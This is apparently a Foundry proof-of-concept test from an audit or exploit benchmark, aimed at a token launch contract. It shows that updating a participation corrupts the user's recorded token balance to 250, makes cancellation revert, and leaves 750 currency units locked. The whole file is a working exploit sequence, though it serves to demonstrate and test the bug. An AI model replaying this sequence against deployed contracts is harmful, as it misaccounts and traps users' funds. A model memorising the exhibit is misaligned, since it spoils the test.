// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";

contract Exploit_312_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = user1;
        _victim(attacker);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        uint256 unit = 10 ** launch.tokenDecimals();
        uint256 initialBal = currency.balanceOf(attacker);

        _configureGroup(unit);
        _participate(attacker, testLaunchParticipationId, 1000 * unit);

        bytes32 newId = keccak256("newParticipation");
        _update(attacker, testLaunchParticipationId, newId, 500 * unit);

        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId),
            250 * unit,
            "userTokens should be corrupted to 250"
        );

        vm.expectRevert();
        _cancel(attacker, newId);

        assertEq(
            initialBal - currency.balanceOf(attacker),
            750 * unit,
            "750 currency should remain locked"
        );
    }

    function _configureGroup(uint256 unit) private {
        LaunchGroupSettings memory settings = _setupLaunchGroup();
        settings.minTokenAmountPerUser = 100 * unit;
        _updateLaunchGroupSettings(settings);

        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 15 * 10 ** 17, isEnabled: true})
        );
    }

    function _participate(address user, bytes32 partId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: testUserId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(address user, bytes32 prevId, bytes32 newId, uint256 tokenAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user);
        launch.updateParticipation(req, sig);
    }

    function _cancel(address user, bytes32 partId) private {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: testUserId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user);
        launch.cancelParticipation(req, sig);
    }
}
